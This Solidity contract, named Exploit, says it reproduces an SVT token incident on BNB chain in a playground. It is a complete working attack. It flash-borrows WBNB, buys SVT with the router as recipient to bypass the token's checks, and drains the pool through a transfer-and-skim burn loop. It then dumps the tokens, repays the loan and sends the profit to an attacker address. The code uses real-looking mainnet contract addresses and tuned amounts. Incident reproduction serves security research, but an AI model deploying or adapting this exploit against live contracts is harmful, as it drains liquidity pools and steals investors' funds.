// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

// Playground reproduction of the 2026-11 SVT incident.
// The Foundry suite deals 1 SVT for the dust LP ticket. This contract buys
// that 1 SVT with a slice of the borrowed WBNB, then follows the same path:
// router-recipient purchase, reserve-burn loop, dump, repay.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IWBNB is IERC20 {
    function withdraw(uint256) external;
}

interface ISVT is IERC20 {
    function minPoolReserve() external view returns (uint256);
}

interface IPair is IERC20 {
    function getReserves() external view returns (uint112 r0, uint112 r1, uint32 ts);
    function mint(address to) external returns (uint256 liquidity);
    function skim(address to) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
    function removeLiquidityETHSupportingFeeOnTransferTokens(
        address token,
        uint256 liquidity,
        uint256 amountTokenMin,
        uint256 amountETHMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountETH);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IWBNB constant WBNB = IWBNB(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    ISVT constant SVT = ISVT(0x8346dE321D8a9984d047DBef7110a133F631A074);
    IPair constant PAIR = IPair(0x696827A935346A7448f2d6fEf502F2e48be54962);
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);

    uint256 constant FLASH_AMOUNT = 112_499_271_613_291_967_374;
    uint256 constant BUY_BUDGET = 112_376_894_718_573_399_428;
    uint256 constant SEED_BUDGET = 0.02 ether;
    uint256 constant SEED = 1e18;
    uint256 constant SWEEP_LP = 600;

    uint256 lpTicket;

    function run() external {
        MOOLAH.flashLoan(address(WBNB), FLASH_AMOUNT, "");
        uint256 profit = WBNB.balanceOf(address(this));
        (, uint112 left,) = PAIR.getReserves();
        require(profit > 100 ether, "profit");
        require(uint256(left) < 1 ether, "pool");
        require(WBNB.transfer(ATTACKER, profit), "pay");
    }

    function onMoolahFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == address(MOOLAH), "bad caller");
        _buySeed();
        _buyStockViaRouterBypass();
        _burnLoop();
        _dumpStock();
        require(WBNB.approve(address(MOOLAH), assets), "repay");
    }

    // Buy a little SVT straight to this contract. The pinned quota ledger
    // accepts the phase-1 purchase. One SVT of the proceeds becomes the LP ticket.
    function _buySeed() internal {
        require(WBNB.approve(address(ROUTER), SEED_BUDGET), "seed approve");
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(SVT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            SEED_BUDGET, 0, path, address(this), block.timestamp
        );
        require(SVT.balanceOf(address(this)) >= SEED, "seed short");
    }

    function _buyStockViaRouterBypass() internal {
        require(SVT.transfer(address(PAIR), SEED), "seed transfer");
        require(WBNB.transfer(address(PAIR), 5000), "wbnb dust");
        lpTicket = PAIR.mint(address(this));
        require(PAIR.approve(address(ROUTER), lpTicket), "lp approve");

        require(WBNB.approve(address(ROUTER), BUY_BUDGET), "buy approve");
        address[] memory buyPath = new address[](2);
        buyPath[0] = address(WBNB);
        buyPath[1] = address(SVT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            BUY_BUDGET, 0, buyPath, address(ROUTER), block.timestamp
        );
        _sweepRouter();
    }

    function _sweepRouter() internal {
        ROUTER.removeLiquidityETHSupportingFeeOnTransferTokens(
            address(SVT), SWEEP_LP, 0, 0, address(this), block.timestamp
        );
    }

    function _burnLoop() internal {
        uint256 floor = SVT.minPoolReserve();
        for (uint256 i = 0; i < 400; i++) {
            uint256 pairBal = SVT.balanceOf(address(PAIR));
            if (pairBal <= floor + 30e18) break;
            uint256 amount = (pairBal * 31) / 1000;
            uint256 bal = SVT.balanceOf(address(this));
            if (amount > bal) amount = bal;
            if (amount == 0) break;
            require(SVT.transfer(address(PAIR), amount), "sell");
            PAIR.skim(address(ROUTER));
        }
        _sweepRouter();
    }

    function _dumpStock() internal {
        uint256 stock = SVT.balanceOf(address(this));
        require(SVT.approve(address(ROUTER), stock), "sell approve");
        address[] memory sellPath = new address[](2);
        sellPath[0] = address(SVT);
        sellPath[1] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            stock, 0, sellPath, address(this), block.timestamp
        );
    }

    receive() external payable {}
}
